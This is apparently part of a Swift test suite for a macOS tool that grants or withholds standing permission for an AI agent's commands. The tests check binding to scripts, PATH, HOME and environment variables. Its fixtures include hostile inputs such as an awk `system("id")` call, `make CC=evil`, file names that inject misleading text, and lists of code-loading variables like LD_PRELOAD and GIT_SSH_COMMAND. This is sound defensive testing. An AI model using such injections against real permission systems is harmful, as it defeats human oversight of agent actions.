    /// What the request says of the tool's own additions: names with a hash each. A name without one (an older tool)
    /// says nothing, and nothing is granted.
    func testARequestSaysWhatItAddsByHash() throws {
        var request = AgentRequest(type: .use, id: 1)
        XCTAssertNil(request.added, "a request that does not say")
        request.setAdded([("REGION", "eu-planted-value"), ("EMPTY", "")])
        XCTAssertEqual(request.environment, ["REGION", "EMPTY"])
        XCTAssertEqual(request.added, ["REGION": AgentEnvironment.digest("eu-planted-value"), "EMPTY": AgentEnvironment.digest("")])
        XCTAssertFalse(String(decoding: AgentCoding.encode(request), as: UTF8.self).contains("eu-planted-value"), "no value leaves the tool")
        let decoded = try JSONDecoder().decode(AgentRequest.self, from: AgentCoding.encode(request))
        XCTAssertEqual(decoded.added, request.added)
        request.environmentDigests = ["REGION": AgentEnvironment.digest("eu-planted-value")]
        XCTAssertNil(request.added, "EMPTY has no hash")
        request.environmentDigests = nil
        XCTAssertNil(request.added, "names alone, as an older tool sends them")
        request.environment = []
        XCTAssertEqual(request.added, [:], "nothing added needs no hash")
    }

    /// The line is the app's own sentence. A file or a tool named like a piece of it is said in general words, so the
    /// name cannot add to what the line says.
    func testTheWindowsLineShowsOnlyPlainNames() throws {
        XCTAssertEqual(AgentProgramRule.word("Scripts/release-direct.sh", or: "that file"), "Scripts/release-direct.sh")
        XCTAssertEqual(AgentProgramRule.word("~/bin/tool_2+x@1.py", or: "that file"), "~/bin/tool_2+x@1.py")
        for name in ["a b.sh", "a.sh). Not bound: nothing (", "a,b", "a:b", "é.sh", "a\nb", "", String(repeating: "a", count: 121)] {
            XCTAssertEqual(AgentProgramRule.word(name, or: "that file"), "that file", name)
        }
        let odd = "Scripts/a.sh and everything it runs. Not bound: nothing"
        try "#!/bin/sh\n".write(to: project.appendingPathComponent(odd), atomically: true, encoding: .utf8)
        chmod(project.appendingPathComponent(odd).path, 0o755)
        XCTAssertEqual(
            binding([odd])?.scope?.text,
            "A standing permission is bound to the content of that file and the value of PATH. Not bound: its arguments and the files it runs."
        )
        XCTAssertEqual(
            binding(["sh", odd], program: "/bin/sh")?.scope?.text,
            "A standing permission is bound to sh, its options, the content of that file and the value of PATH. Not bound: the script's arguments and the files it runs."
        )
        XCTAssertEqual(
            binding(["xcrun", "strings). Not bound: nothing (", "x"])?.scope?.text,
            "A standing permission is bound to xcrun, the tool's name, its arguments and the value of PATH. Not bound: the files it reads or runs."
        )
        XCTAssertEqual(
            binding(["xcrun", "strings", "x"])?.scope?.text,
            "A standing permission is bound to xcrun, the tool's name (strings), its arguments and the value of PATH. Not bound: the files it reads or runs."
        )
        // A launcher is told by the name it was typed with; the file it leads to may be named anything.
        let named = project.appendingPathComponent("everything. Not bound: nothing, and")
        try "#!/bin/sh\n".write(to: named, atomically: true, encoding: .utf8)
        chmod(named.path, 0o755)
        try FileManager.default.createDirectory(at: project.appendingPathComponent("bin"), withIntermediateDirectories: true)
        try FileManager.default.createSymbolicLink(at: project.appendingPathComponent("bin/npx"), withDestinationURL: named)
        XCTAssertEqual(
            binding(["bin/npx", "wrangler", "deploy"])?.scope?.text,
            "A standing permission is bound to the launcher, the package's name, its settings files, the arguments and the value of PATH. Not bound: the package's code."
        )
        XCTAssertEqual(
            binding(["npx", "wrangler", "deploy"], program: tool("npx"))?.scope?.text,
            "A standing permission is bound to npx, the package's name, its settings files, the arguments and the value of PATH. Not bound: the package's code."
        )
        try "all:\n".write(to: project.appendingPathComponent("GNUmakefile"), atomically: true, encoding: .utf8)
        XCTAssertEqual(
            binding(["make", "-f", "GNUmakefile", "release"])?.scope?.text,
            "A standing permission is bound to make, the content of GNUmakefile, the targets and the value of PATH. Not bound: the files its recipes run."
        )
    }

    /// Shells, git and npm read their settings from HOME. Anywhere but the owner's home folder, nothing is granted, and
    /// the window says why.
    func testHOMEMustBeTheOwnersHomeFolder() {
        let reason = "The command's HOME is not your home folder, where programs read their settings."
        XCTAssertEqual(why(["Scripts/a.sh"], environment: ["HOME": project.path]), reason)
        XCTAssertEqual(why(["Scripts/a.sh"], environment: ["HOME": home + "/"]), reason)
        XCTAssertEqual(why(["Scripts/a.sh"], environment: ["HOME": ""]), reason)
        XCTAssertEqual(why(["sh", "Scripts/a.sh"], program: "/bin/sh", environment: ["HOME": "/tmp"]), reason)
        let script = project.appendingPathComponent("Scripts/a.sh").path
        XCTAssertEqual(
            AgentProgramRule.bind(program: script, argv: ["Scripts/a.sh"], cwd: project.path, project: project.path, environment: AgentEnvironment(["PATH": "/usr/bin"]), added: [:]),
            .asksEveryTime(reason), "not set at all"
        )
        XCTAssertEqual(why(["Scripts/a.sh"], added: ["HOME": home]), "The command's HOME is set by its .env.pp.")
        XCTAssertEqual(
            why(["env", "HOME=\(project.path)", "Scripts/a.sh"]),
            "env sets HOME to a folder that is not your home folder, where programs read their settings."
        )
        XCTAssertNotNil(binding(["env", "HOME=\(home)", "Scripts/a.sh"]))
        XCTAssertNotNil(binding(["Scripts/a.sh"]))
        // The home folder is the user database's, not what this process's own HOME says.
        XCTAssertEqual(home, String(cString: getpwuid(getuid()).pointee.pw_dir))
    }

    /// Variables that name a program git, ssh or zsh runs, or settings git reads before the repository's own.
    func testGitSSHAndPromptVariablesAsk() {
        let names = [
            "PROMPT4", "GIT_SSH_COMMAND", "GIT_SSH", "GIT_CONFIG_COUNT", "GIT_CONFIG_KEY_0", "GIT_CONFIG_VALUE_0", "GIT_CONFIG_KEY_12",
            "GIT_CONFIG_GLOBAL", "GIT_CONFIG_SYSTEM", "GIT_CONFIG_PARAMETERS", "GIT_EXEC_PATH", "GIT_ASKPASS", "SSH_ASKPASS",
        ]
        for name in names {
            XCTAssertEqual(why(["Scripts/a.sh"], environment: [name: "/tmp/x"]), "Started with \(name) set, which makes programs load other code.")
            XCTAssertEqual(why(["Scripts/a.sh"], added: [name: "/tmp/x"]), "Started with \(name) set, which makes programs load other code.")
            asks(["env", "\(name)=/tmp/x", "Scripts/a.sh"])
            XCTAssertTrue(AgentProgramRule.isCodeLoading(name), name)
        }
        // Set to nothing, the askpass variables name no program: agent hosts start their commands that way.
        for name in ["GIT_ASKPASS", "SSH_ASKPASS"] {
            let empty = binding(["Scripts/a.sh"], environment: [name: ""])
            XCTAssertNotNil(empty, name)
            XCTAssertNotEqual(empty?.key, binding(["Scripts/a.sh"])?.key, "\(name) set to nothing is bound as that")
        }
        for name in ["GIT_SSH_COMMAND", "GIT_SSH", "GIT_CONFIG_GLOBAL", "PROMPT4", "BASH_ENV"] {
            asks(["Scripts/a.sh"], environment: [name: ""])
        }
    }

    /// Which of two values a program takes is its own choice.
    func testABoundVariableSetTwiceAsks() {
        let script = project.appendingPathComponent("Scripts/a.sh").path
        func verdict(_ entries: [(name: String, value: String)]) -> AgentProgramVerdict {
            AgentProgramRule.bind(
                program: script, argv: ["Scripts/a.sh"], cwd: project.path, project: project.path,
                environment: AgentEnvironment(entries: [("HOME", home)] + entries), added: [:]
            )
        }
        XCTAssertEqual(verdict([("PATH", "/usr/bin"), ("PATH", "/tmp/evil")]), .asksEveryTime("PATH is set twice in the command's environment."))
        XCTAssertEqual(verdict([("PATH", "/usr/bin"), ("HOME", "/tmp")]), .asksEveryTime("HOME is set twice in the command's environment."))
        XCTAssertEqual(verdict([("GIT_ASKPASS", ""), ("GIT_ASKPASS", "/tmp/x")]), .asksEveryTime("GIT_ASKPASS is set twice in the command's environment."))
        if case .asksEveryTime = verdict([("PATH", "/usr/bin"), ("TERM", "a"), ("TERM", "b")]) { XCTFail("an unbound variable twice changes nothing") }
    }

    /// No argument, name or target can be read as another part of the key.
    func testTheKeysPartsCannotStandInForOneAnother() {
        func key(targets: [String] = [], contents: [String: String] = [:], environment: [String: String]? = [:], added: [String: String]? = [:]) -> String {
            AgentProgramBinding(program: "/p", targets: targets, contents: contents, display: "p", environment: environment, added: added).key
        }
        XCTAssertNotEqual(key(targets: ["a", "b"]), key(targets: ["a\u{1F}b"]))
        XCTAssertNotEqual(key(targets: ["a", "b"]), key(targets: ["ab"]))
        XCTAssertNotEqual(key(targets: ["PATH", "x"]), key(environment: ["PATH": "x"]))
        XCTAssertNotEqual(key(contents: ["PATH": "x"]), key(environment: ["PATH": "x"]))
        XCTAssertNotEqual(key(environment: ["PATH": "x"]), key(added: ["PATH": "x"]))
        XCTAssertNotEqual(key(environment: ["A": "1", "B": "2"]), key(environment: ["A": "1B2"]))
        XCTAssertNotEqual(key(environment: nil), key(environment: [:]), "a grant from before values were bound")
        XCTAssertEqual(key(environment: ["A": "1", "B": "2"]), key(environment: ["B": "2", "A": "1"]))
        // The words for the window are not part of it.
        var worded = AgentProgramBinding(program: "/p", display: "p", environment: [:], added: [:])
        worded.scope = AgentProgramScope(bound: ["x"], notBound: "y")
        XCTAssertEqual(worded.key, key())
    }

    /// One line for the window: what a standing permission is bound to, and what it is not.
    func testTheScopeSaysWhatIsBoundAndWhatIsNot() throws {
        XCTAssertEqual(
            binding(["npm", "run", "deploy"], program: tool("npm"))?.scope?.text,
            "A standing permission is bound to npm, the content of package.json, npm's settings files, the arguments and the value of PATH. Not bound: the scripts package.json runs, and their files."
        )
        XCTAssertEqual(
            binding(["Scripts/a.sh"], environment: ["HTTPS_PROXY": "p", "GIT_DIR": "g"], added: ["REGION": "eu"])?.scope?.text,
            "A standing permission is bound to the content of Scripts/a.sh and the values of PATH and 3 more variables. Not bound: its arguments and the files it runs."
        )
        XCTAssertEqual(
            binding(["sh", "-e", "Scripts/a.sh"], program: "/bin/sh", added: ["REGION": "eu"])?.scope?.text,
            "A standing permission is bound to sh, its options, the content of Scripts/a.sh and the values of PATH and 1 more variable. Not bound: the script's arguments and the files it runs."
        )
        XCTAssertEqual(
            binding(["curl", "https://example.com"])?.scope?.text,
            "A standing permission is bound to this exact command, the program's path and the value of PATH. Not bound: the files it reads or runs."
        )
        XCTAssertEqual(
            binding(["git", "push"], program: tool("git"))?.scope?.text,
            "A standing permission is bound to this exact command, the program's file and the value of PATH. Not bound: the files it reads or runs.",
            "a program outside the system's folders is bound by its file as well"
        )
        XCTAssertEqual(
            binding(["make", "release"])?.scope?.text,
            "A standing permission is bound to make, the content of Makefile, the targets and the value of PATH. Not bound: the files its recipes run."
        )
        XCTAssertEqual(
            binding(["env", "FOO=1", "Scripts/a.sh"])?.scope?.text,
            "A standing permission is bound to env, its options and the variables it sets, the content of Scripts/a.sh and the value of PATH. Not bound: its arguments and the files it runs."
        )
        XCTAssertEqual(AgentProgramRule.variablesText(inherited: ["HOME": "h", "TMPDIR": "t"], added: [:]), "the value of 1 variable")
        XCTAssertEqual(AgentProgramRule.variablesText(inherited: ["TMPDIR": "t"], added: ["A": "a"]), "the values of 2 variables")
        XCTAssertNil(AgentProgramRule.variablesText(inherited: ["HOME": "h"], added: [:]))
        for argv in [["python3", "tool.py"], ["env", "Scripts/a.sh"], ["xcrun", "notarytool"], ["xcrun", "strings", "x"]] {
            XCTAssertNotNil(binding(argv)?.scope, "\(argv)")
        }
        for (argv, name) in [(["npx", "wrangler"], "npx"), (["uv", "run", "tool.py"], "uv"), (["node", "upload.js"], "node")] {
            XCTAssertNotNil(binding(argv, program: tool(name))?.scope, "\(argv)")
        }
    }

    /// The kernel's environment block is read to its end: an empty entry hides nothing after it.
    func testAnEmptyEnvironmentEntryHidesNothing() {
        var bytes: [UInt8] = []
        withUnsafeBytes(of: Int32(1)) { bytes += $0 }
        for part in ["/bin/tool", "", "", "tool", "A=1", "", "BASH_ENV=/tmp/x", "ptr_munge="] { bytes += Array(part.utf8) + [0] }
        XCTAssertEqual(LiveProcessFacts.environment(procargs: bytes, size: bytes.count).names, ["A", "BASH_ENV", "ptr_munge"])
    }

    /// The block's values: hashed for the bound names, as their bytes are, and kept for no other.
    func testTheEnvironmentBlocksValuesAreHashedNotKept() {
        var bytes: [UInt8] = []
        withUnsafeBytes(of: Int32(2)) { bytes += $0 }
        let parts: [[UInt8]] = [
            "/bin/tool", "", "tool", "PATH=/not/the/environment",
            "SECRET=planted-value", "PATH=/a:/b=c", "HOME=/Users/me", "", "HTTPS_PROXY=", "GIT_DIR", "PATH=/later",
        ].map { Array($0.utf8) } + [Array("TMPDIR=".utf8) + [0xFF, 0xFE]]
        for part in parts { bytes += part + [0] }
        let read = LiveProcessFacts.environment(procargs: bytes, size: bytes.count)
        XCTAssertEqual(read.names, ["SECRET", "PATH", "HOME", "HTTPS_PROXY", "GIT_DIR", "PATH", "TMPDIR"], "the two arguments are not the environment")
        XCTAssertEqual(read.digests["PATH"], AgentEnvironment.digest("/a:/b=c"), "everything after the first =")
        XCTAssertEqual(read.digests["HOME"], AgentEnvironment.digest("/Users/me"))
        XCTAssertEqual(read.digests["HTTPS_PROXY"], AgentEnvironment.digest(""))
        XCTAssertEqual(read.digests["GIT_DIR"], AgentEnvironment.digest(""), "an entry with no = has no value")
        XCTAssertNil(read.digests["SECRET"], "nothing is kept of a variable that is not bound")
        XCTAssertEqual(read.repeated, ["PATH"])
        // Bytes that are not text are hashed as they are: two such values are not taken for one another.
        XCTAssertNotEqual(read.digests["TMPDIR"], AgentEnvironment.digest(String(decoding: [0xFF, 0xFE] as [UInt8], as: UTF8.self)))
        XCTAssertEqual(read, AgentEnvironment(entries: [("SECRET", "x"), ("PATH", "/a:/b=c"), ("HOME", "/Users/me"), ("HTTPS_PROXY", ""), ("GIT_DIR", ""), ("PATH", "y")]).with(parts.last!))
    }

    /// This test process's own environment, read from the kernel as the app reads the tool's.
    func testTheLiveEnvironmentIsRead() throws {
        let read = try XCTUnwrap(LiveProcessFacts.shared.environment(getpid()))
        XCTAssertTrue(read.names.contains("PATH"))
        XCTAssertEqual(read.digests["PATH"], AgentEnvironment.digest(try XCTUnwrap(ProcessInfo.processInfo.environment["PATH"])))
        XCTAssertEqual(LiveProcessFacts.shared.environmentNames(getpid()), read.names)
    }

    func testUnknownLaunchersAndUnreadOptionsAsk() {
        asks(["xargs", "sh"])
        asks(["sudo", "Scripts/a.sh"], program: "/usr/bin/sudo")
        asks(["swift", "run"], program: "/usr/bin/swift")
        asks(["awk", "BEGIN{system(\"id\")}"], program: "/usr/bin/awk")
        asks(["node", "-r", "./x.js", "upload.js"], program: tool("node"))
        asks(["bash", "--rcfile", "x", "Scripts/a.sh"], program: "/bin/bash")
        asks(["make", "CC=evil"], program: "/usr/bin/make")
        asks(["env", "PATH=/tmp", "curl"])
        asks(["env", "BASH_ENV=/tmp/x", "Scripts/a.sh"])
        asks(["sh", "Scripts/missing.sh"], program: "/bin/sh")
    }

    /// A link named `deploy` to /bin/sh is read as sh.
    func testALinkToAShellIsReadAsTheShell() throws {
        let link = project.appendingPathComponent("deploy")
        try FileManager.default.createSymbolicLink(atPath: link.path, withDestinationPath: "/bin/sh")
        asks(["./deploy", "-c", "echo"], program: link.path)
    }

    func testCodeLoadingVariablesAsk() {
        for variable in ["BASH_ENV", "NODE_OPTIONS", "PYTHONPATH", "DYLD_INSERT_LIBRARIES", "LD_PRELOAD", "PERL5OPT", "RUBYOPT"] {
            asks(["Scripts/a.sh"], environment: [variable: "x"])
        }
        XCTAssertNotNil(binding(["Scripts/a.sh"]))
        XCTAssertEqual(why(["Scripts/a.sh"], environment: ["BASH_ENV": "x"]), "Started with BASH_ENV set, which makes programs load other code.")
    }

    /// The tool's resolved program must be the typed command's.
    func testAProgramThatDoesNotMatchTheCommandAsks() {
        asks(["curl"], program: "/bin/sh")
        asks(["Scripts/a.sh"], program: project.appendingPathComponent("Scripts/b.sh").path)
        XCTAssertEqual(
            AgentProgramRule.bind(program: nil, argv: ["curl"], cwd: project.path, project: project.path, environment: AgentEnvironment(plain), added: [:]),
            .asksEveryTime("There is no command to bind it to.")
        )
    }

    func testInterpretersAndTools() throws {
        let python = try XCTUnwrap(binding(["python3", "tool.py", "--upload"]))
        XCTAssertEqual(python.display, "python3 tool.py")
        XCTAssertEqual(python.contents.count, 1)
        XCTAssertEqual(binding(["python3", "-u", "tool.py"])?.key, python.key)
        asks(["python3", "-m", "twine", "upload"])
        XCTAssertEqual(binding(["python3", "-m", "tool"])?.display, "python3 -m tool", "a local module is bound by its content")
        XCTAssertEqual(binding(["node", "upload.js"], program: tool("node"))?.display, "node upload.js")
        let notarytool = try XCTUnwrap(binding(["xcrun", "notarytool", "submit", "x.dmg"]))
        XCTAssertEqual(notarytool.display, "xcrun notarytool")
        XCTAssertNotEqual(notarytool.key, binding(["xcrun", "altool"])?.key)
        XCTAssertEqual(binding(["xcrun", "notarytool", "submit", "y.dmg"])?.key, notarytool.key, "Apple's release tools take another file each time")
        XCTAssertNotEqual(binding(["xcrun", "--sdk", "macosx", "notarytool"])?.key, notarytool.key, "the SDK is bound")
        let deploy = try XCTUnwrap(binding(["npm", "run", "deploy"], program: tool("npm")))
        XCTAssertEqual(deploy.display, "npm run deploy")
        XCTAssertTrue(deploy.contents.keys.contains { $0.hasSuffix("/package.json") }, "bound to package.json")
        XCTAssertEqual(deploy.contents[AgentProgramRule.realPath(project.path)! + "/.npmrc"], "absent")
        XCTAssertNotEqual(deploy.key, binding(["npm", "run", "test"], program: tool("npm"))?.key)
        asks(["npm", "exec", "x"], program: tool("npm"))
        let make = try XCTUnwrap(binding(["make", "release"]))
        XCTAssertEqual(make.display, "make release")
        XCTAssertNotEqual(make.key, binding(["make", "clean"])?.key)
        try "changed\n".write(to: project.appendingPathComponent("Makefile"), atomically: true, encoding: .utf8)
        XCTAssertNotEqual(make.key, binding(["make", "release"])?.key)
        XCTAssertEqual(binding(["npx", "-y", "wrangler", "deploy"], program: tool("npx"))?.display, "npx wrangler deploy")
        XCTAssertNotEqual(binding(["npx", "wrangler", "deploy"], program: tool("npx"))?.key, binding(["npx", "wrangler", "tail"], program: tool("npx"))?.key)
        XCTAssertEqual(binding(["uv", "run", "tool.py"], program: tool("uv"))?.display, "uv run tool.py")
    }

    func testFamilies() {
        XCTAssertEqual(AgentProgramRule.family("python3.12"), "python")
        XCTAssertEqual(AgentProgramRule.family("Python3"), "python")
        XCTAssertEqual(AgentProgramRule.family("-zsh"), "zsh")
        XCTAssertEqual(AgentProgramRule.family("python3-intel64"), "python")
        XCTAssertEqual(AgentProgramRule.family("tsx"), "node")
        XCTAssertEqual(AgentProgramRule.family("git"), "git")
        XCTAssertEqual(AgentProgramRule.family("node22"), "node")
    }
}

/// Facts that do not read environments: the default answer counts as unreadable.
private struct ProcessFactsWithoutEnvironment: ProcessFacts {
    func info(_ pid: Int32) -> ProcessRecord? { nil }
    func workingDirectory(_ pid: Int32) -> String? { nil }
    func arguments(_ pid: Int32) -> [String] { [] }
    func sessionID(_ pid: Int32) -> Int32? { nil }
    func signature(_ pid: Int32) -> (team: String?, identifier: String?, signer: String?) { (nil, nil, nil) }
}

private extension AgentEnvironment {
    /// With a last `TMPDIR` entry whose value is `entry`'s bytes after the `=`.
    func with(_ entry: [UInt8]) -> AgentEnvironment {
        var next = self
        next.add(name: "TMPDIR", value: entry.dropFirst("TMPDIR=".utf8.count))
        return next
    }
}
